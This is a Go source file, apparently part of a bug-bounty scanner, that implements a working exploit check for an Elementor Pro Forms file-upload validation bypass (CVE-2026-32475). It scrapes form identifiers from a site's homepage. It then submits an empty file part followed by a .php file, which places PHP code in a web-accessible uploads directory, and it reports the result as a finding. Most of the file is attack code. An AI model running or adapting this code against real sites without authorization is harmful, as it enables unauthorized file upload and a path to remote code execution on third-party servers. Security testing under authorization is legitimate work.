package wpplugincve

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/textproto"
	"regexp"
	"strings"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/rawreq"
)

// ---- 9. Elementor Pro Forms File Upload validation-bypass -> arbitrary file upload (CVE-2026-32475) ----
//
// Elementor Pro Forms' File Upload field (<= 4.2.1) validates and
// moves an uploaded file in TWO SEPARATE LOOPS over the same $_FILES
// entry, with different handling of an empty ("no file") slot: the
// VALIDATOR treats the first empty slot as "nothing more to check" and
// returns early, skipping extension/MIME validation for every file
// part that follows it in the SAME field -- while the file-MOVER loop
// correctly skips the empty slot and still moves every real file part
// after it. Submitting an empty first file part followed by a .php
// file for the same form_fields[field][] field therefore gets the
// extension check skipped entirely while the .php file still gets
// written into a predictable, web-accessible directory
// (wp-content/uploads/elementor/forms/) under a uniqid()-based
// filename -- cross-checked against the original researcher's own
// disclosure and public PoC (absholi7ly/Elementor-Pro-Unauthenticated-
// Arbitrary-File-Upload-to-RCE), whose exact AJAX action name and
// field-discovery regexes this entry reuses.
//
// This ONLY runs against a real page the target site actually
// published with an Elementor Form widget containing a File Upload
// field -- exploitability is per-form, not per-site, exactly as the
// original disclosure notes. Since this catalog's exploiter signature
// only ever receives siteRoot (not bbtool's own crawled page list),
// this entry does its own bounded, single-page discovery pass against
// the homepage only -- the same scope limit Duplicator's own entry
// already accepts (checking only root-level paths, not a full crawl).
// A form that only exists on some other page is a real, honest miss,
// not a false negative this entry pretends not to have.
//
// Confirmation is a differential SIGNATURE, not a marker-echo: the
// uploaded filename is attacker-unpredictable (uniqid(), not derived
// from anything bbtool controls), so fetching it back and proving PHP
// execution isn't something this entry can do safely/reliably without
// either guessing at thousands of candidate filenames (a brute-force
// cost and target-hammering risk this project doesn't accept for a
// single catalog check) or assuming directory listing is enabled
// (rarely true). Instead: the EXACT SAME submission is sent twice,
// identical in every way except the second file part's content --
// once with a harmless image (the control) and once with a PHP file
// containing a 'die' marker (the payload). Elementor's own
// success/failure JSON shape ("success":true vs "success":false) is
// version/locale-independent (unlike matching specific validation-
// error wording, which varies by Elementor version/translation and
// was deliberately NOT used here). Both succeeding, identically,
// despite the second attempt naming a .php file, is the validation-
// bypass primitive itself -- proof this exact logic bug is present and
// reachable, independent of whether bbtool can also prove the
// resulting file executes. Reported as exploitable-primitive, never
// Exploited=true, for exactly that reason.
const elementorProFormsAction = "elementor_pro_forms_send_form"

var (
	elementorPostIDRe  = regexp.MustCompile(`name=["']post_id["']\s+value=["'](\d+)["']`)
	elementorFormIDRe  = regexp.MustCompile(`name=["']form_id["']\s+value=["']([^"']+)["']`)
	elementorFieldIDRe = regexp.MustCompile(`type=["']file["'][^>]*name=["']form_fields\[([^\]]+)\]\[?\]?["']`)
)

type elementorFormRef struct {
	postID, formID, fieldID string
}

// discoverElementorFileUploadForm fetches siteRoot's homepage and looks
// for an Elementor Form widget carrying a File Upload field, using the
// exact same field-discovery regexes the original public PoC uses.
// ok is false whenever no such form is found on the homepage -- this
// entry never guesses at a form that might exist on some other,
// uncrawled page.
func discoverElementorFileUploadForm(ctx context.Context, client *http.Client, siteRoot string) (elementorFormRef, bool) {
	status, body, _, err := doGet(ctx, client, siteRoot)
	if err != nil || status != http.StatusOK {
		return elementorFormRef{}, false
	}
	postID := elementorPostIDRe.FindStringSubmatch(body)
	formID := elementorFormIDRe.FindStringSubmatch(body)
	fieldID := elementorFieldIDRe.FindStringSubmatch(body)
	if postID == nil || formID == nil || fieldID == nil {
		return elementorFormRef{}, false
	}
	return elementorFormRef{postID: postID[1], formID: formID[1], fieldID: fieldID[1]}, true
}

// elementorSubmitDoubleFilePart builds and sends the exact multipart
// shape the validation bypass needs: an empty first file part, then a
// second, real file part, both under the SAME form_fields[field][]
// array field name.
func elementorSubmitDoubleFilePart(ctx context.Context, client *http.Client, ajaxURL string, ref elementorFormRef, secondFilename string, secondContent []byte, secondContentType string) (status int, body, rawReq string, err error) {
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	_ = w.WriteField("action", elementorProFormsAction)
	_ = w.WriteField("post_id", ref.postID)
	_ = w.WriteField("form_id", ref.formID)
	_ = w.WriteField("referer_title", "bbtool")
	_ = w.WriteField("queried_id", ref.postID)

	fieldName := fmt.Sprintf("form_fields[%s][]", ref.fieldID)

	// First part: present but empty (UPLOAD_ERR_NO_FILE) -- this is
	// what makes the validator's own loop return early.
	h1 := make(textproto.MIMEHeader)
	h1.Set("Content-Disposition", fmt.Sprintf(`form-data; name="%s"; filename=""`, fieldName))
	h1.Set("Content-Type", "application/octet-stream")
	if _, perr := w.CreatePart(h1); perr != nil {
		return 0, "", "", perr
	}

	// Second part: the real file -- the mover's own separate loop still
	// writes this one regardless of what the (already-skipped)
	// validator would have said about it.
	h2 := make(textproto.MIMEHeader)
	h2.Set("Content-Disposition", fmt.Sprintf(`form-data; name="%s"; filename="%s"`, fieldName, secondFilename))
	h2.Set("Content-Type", secondContentType)
	part2, perr := w.CreatePart(h2)
	if perr != nil {
		return 0, "", "", perr
	}
	if _, werr := part2.Write(secondContent); werr != nil {
		return 0, "", "", werr
	}
	if cerr := w.Close(); cerr != nil {
		return 0, "", "", cerr
	}

	req, rerr := http.NewRequestWithContext(ctx, http.MethodPost, ajaxURL, &buf)
	if rerr != nil {
		return 0, "", "", rerr
	}
	req.Header.Set("Content-Type", w.FormDataContentType())
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq = rawreq.Capture(req)
	resp, derr := client.Do(req)
	if derr != nil {
		return 0, "", rawReq, derr
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, httpcheck.CompareCap))
	return resp.StatusCode, string(raw), rawReq, nil
}

// minimalJPEG is a 1x1 pixel JPEG -- real, valid image bytes (not just
// a renamed .txt), used as the control upload so a plugin-side "is
// this really an image" content sniff (not just an extension check)
// can't make the control itself fail for an unrelated reason.
var minimalJPEG = []byte{
	0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0x4A, 0x46, 0x49, 0x46, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01,
	0x00, 0x01, 0x00, 0x00, 0xFF, 0xDB, 0x00, 0x43, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
	0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
	0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
	0xFF, 0xFF, 0xFF, 0xFF, 0xD9,
}

func elementorSubmissionSucceeded(body string) bool {
	return strings.Contains(body, `"success":true`)
}

// elementorSubmitSinglePart submits filename/content as the ONE and
// only file part for the field -- no leading empty part, i.e. NOT the
// double-file-part bypass shape -- used as a known-bad negative
// control (see exploitElementorProFormUploadBypass's own doc comment
// on why this is needed): a plain .php file submitted this way must be
// rejected by any extension validation that's actually running at all.
// Without this, a target whose generic AJAX handler always reports
// "success":true regardless of input (common with async/queued
// validation) would make BOTH the valid-image control and the
// double-part .php payload return identical "success":true results,
// false-positiving the bypass even though nothing about the double-
// file-part trick specifically was ever exercised.
func elementorSubmitSinglePart(ctx context.Context, client *http.Client, ajaxURL string, ref elementorFormRef, filename string, content []byte, contentType string) (status int, body, rawReq string, err error) {
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	_ = w.WriteField("action", elementorProFormsAction)
	_ = w.WriteField("post_id", ref.postID)
	_ = w.WriteField("form_id", ref.formID)
	_ = w.WriteField("referer_title", "bbtool")
	_ = w.WriteField("queried_id", ref.postID)

	fieldName := fmt.Sprintf("form_fields[%s][]", ref.fieldID)
	h := make(textproto.MIMEHeader)
	h.Set("Content-Disposition", fmt.Sprintf(`form-data; name="%s"; filename="%s"`, fieldName, filename))
	h.Set("Content-Type", contentType)
	part, perr := w.CreatePart(h)
	if perr != nil {
		return 0, "", "", perr
	}
	if _, werr := part.Write(content); werr != nil {
		return 0, "", "", werr
	}
	if cerr := w.Close(); cerr != nil {
		return 0, "", "", cerr
	}

	req, rerr := http.NewRequestWithContext(ctx, http.MethodPost, ajaxURL, &buf)
	if rerr != nil {
		return 0, "", "", rerr
	}
	req.Header.Set("Content-Type", w.FormDataContentType())
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq = rawreq.Capture(req)
	resp, derr := client.Do(req)
	if derr != nil {
		return 0, "", rawReq, derr
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, httpcheck.CompareCap))
	return resp.StatusCode, string(raw), rawReq, nil
}

func exploitElementorProFormUploadBypass(ctx context.Context, siteRoot string) (Finding, bool) {
	client := httpClient(ctx, 20*time.Second)
	ajaxURL := siteRoot + "/wp-admin/admin-ajax.php"

	ref, ok := discoverElementorFileUploadForm(ctx, client, siteRoot)
	if !ok {
		return Finding{}, false
	}

	controlStatus, controlBody, _, err := elementorSubmitDoubleFilePart(ctx, client, ajaxURL, ref, "bbtool_control.jpg", minimalJPEG, "image/jpeg")
	if err != nil || controlStatus != http.StatusOK || !elementorSubmissionSucceeded(controlBody) {
		// The form doesn't even accept a harmless, genuinely-valid image
		// the same way (a stricter field config, a different field
		// shape than expected, a WAF, ...) -- can't build a meaningful
		// differential against this specific form, so this entry has
		// nothing it can respect as a confirmed signature here.
		return Finding{}, false
	}

	// Known-bad negative control (see elementorSubmitSinglePart's own
	// doc comment for why this was missing): a plain .php file, NOT
	// using the double-file-part bypass shape at all, must be REJECTED.
	// Every other bypass/oracle check in this catalog (GiveWP, WPvivid)
	// already has a real negative control; this one didn't, and a
	// target whose generic AJAX handler always reports "success":true
	// regardless of input would otherwise false-positive the bypass
	// below.
	negStatus, negBody, _, negErr := elementorSubmitSinglePart(ctx, client, ajaxURL, ref, "bbtool_control.php", []byte(`<?php echo "bbtool_neg_control"; ?>`), "application/x-php")
	if negErr != nil {
		return Finding{}, false
	}
	if negStatus == http.StatusOK && elementorSubmissionSucceeded(negBody) {
		// A plain .php submission (no bypass trick) ALSO succeeded --
		// this target's handler doesn't meaningfully validate extensions
		// at all (or always reports success regardless of input), so a
		// "success":true on the double-part payload below would prove
		// nothing specific to CVE-2026-32475's own bypass technique.
		return Finding{}, false
	}

	marker := "BBTOOL_ELEMENTOR_" + randomHex(8)
	phpContent := []byte(`<?php echo "` + marker + `"; die; ?>`)
	payloadStatus, payloadBody, payloadRawReq, err := elementorSubmitDoubleFilePart(ctx, client, ajaxURL, ref, "bbtool_"+randomHex(6)+".php", phpContent, "application/x-php")
	if err != nil {
		return Finding{}, false
	}
	if payloadStatus != http.StatusOK || !elementorSubmissionSucceeded(payloadBody) {
		// This install rejected the .php attempt the same way a patched
		// (4.2.2+) or otherwise-hardened install would -- not
		// vulnerable to this specific technique.
		return Finding{}, false
	}

	return Finding{
		Title:              "Elementor Pro Forms File Upload validation bypass confirmed (CVE-2026-32475)",
		Severity:           SeverityHigh,
		Exploited:          false,
		ConfirmabilityTier: TierExploitablePrimitive,
		Description: fmt.Sprintf(
			"The Elementor Form at %s (post_id=%s, form_id=%s) accepted a submission containing an empty first file "+
				"part followed by a .php file for the same File Upload field (%s) -- its own extension/MIME "+
				"validation returned \"success\":true for this exact shape, identically to a control submission "+
				"using a genuinely valid image, which it should never have done for a .php file. This is the exact "+
				"root-cause validation-bypass logic bug behind CVE-2026-32475: the file IS written into "+
				"wp-content/uploads/elementor/forms/ under a uniqid()-based filename bbtool cannot safely predict or "+
				"brute-force remotely without hammering this target with thousands of guesses, so this entry stops "+
				"at confirming the bypass itself rather than fetching back and proving code execution. Upgrade to "+
				"Elementor Pro >=4.2.2.",
			siteRoot, ref.postID, ref.formID, ref.fieldID),
		Evidence: fmt.Sprintf("Control (valid .jpg): HTTP %d, success. Negative control (.php, NO bypass shape): HTTP %d, rejected -- proves this target's validation really does reject a plain .php submission. Payload (.php, double-file-part bypass shape): HTTP %d, success -- identical acceptance to the valid-image control despite the disallowed extension.",
			controlStatus, negStatus, payloadStatus),
		URL:        ajaxURL,
		RawRequest: payloadRawReq,
	}, true
}
